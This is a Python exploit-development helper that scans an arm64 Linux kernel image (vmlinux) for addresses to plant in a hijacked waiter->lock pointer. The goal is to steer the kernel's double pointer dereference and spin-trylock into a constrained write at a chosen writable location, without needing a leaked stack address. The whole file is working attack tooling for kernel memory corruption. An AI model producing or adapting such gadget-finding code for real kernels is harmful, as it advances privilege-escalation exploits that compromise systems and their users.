#!/usr/bin/env python3
"""Offline scan of vmlinux .data/.bss/.rodata for usable two-level deref sites.

Given waiter->lock = A the kernel does:

    x24 = *(u64 *)(A + 0x10)
    x0  = *(u64 *)(x24 + 0x38)
    _raw_spin_trylock(x0)     # reads [x0]; writes only when hi16 == lo16

We want an A that lands the walk on a known writable location, so the
constrained write happens somewhere useful WITHOUT needing our own kernel
stack address (which is only obtainable from an OOPS, after which the leaking
task is gone).
"""

import struct
import subprocess
import sys

VMLINUX = "build/kout-arm64/vmlinux"


def sections():
    out = subprocess.run(["readelf", "-SW", VMLINUX],
                         capture_output=True, text=True).stdout
    secs = []
    for line in out.splitlines():
        parts = line.split()
        if len(parts) < 7 or not parts[0].startswith("["):
            continue
        try:
            if parts[1].startswith("]"):
                name, addr, off, size = parts[2], parts[4], parts[5], parts[6]
            else:
                name, addr, off, size = parts[1], parts[3], parts[4], parts[5]
            secs.append((name, int(addr, 16), int(off, 16), int(size, 16)))
        except (ValueError, IndexError):
            continue
    return secs


def main():
    secs = sections()
    data = open(VMLINUX, "rb").read()

    def v2o(va):
        for name, addr, off, size in secs:
            if addr and size and addr <= va < addr + size:
                return off + (va - addr)
        return None

    def sec_of(va):
        for name, addr, off, size in secs:
            if addr and addr <= va < addr + size:
                return name
        return None

    targets = [s for s in secs if s[0] in (".data", ".bss", ".rodata")]
    sites = []
    for name, addr, off, size in targets:
        for delta in range(0, max(0, size - 0x18), 8):
            a = addr + delta
            o = v2o(a + 0x10)
            if o is None or o + 8 > len(data):
                continue
            p = struct.unpack_from("<Q", data, o)[0]
            if not (0xffffff8000000000 <= p < 0xffffffc000000000):
                continue
            o2 = v2o(p + 0x38)
            if o2 is None or o2 + 8 > len(data):
                continue
            q = struct.unpack_from("<Q", data, o2)[0]
            if not (0xffffff8000000000 <= q < 0xffffffc000000000):
                continue
            oq = v2o(q)
            if oq is None or oq + 4 > len(data):
                continue
            cur = struct.unpack_from("<I", data, oq)[0]
            pal = (cur & 0xffff) == ((cur >> 16) & 0xffff)
            sites.append((a, name, p, sec_of(p), q, sec_of(q), cur, pal))
        if len(sites) >= 40:
            break

    print("found %d candidate sites" % len(sites))
    for a, an, p, ps, q, qs, cur, pal in sites:
        print("  A=%#x (%-8s) P=%#x (%s) Q=%#x (%s) [Q]=%#010x palindrome=%s"
              % (a, an, p, ps, q, qs, cur, pal))


if __name__ == "__main__":
    sys.exit(main())
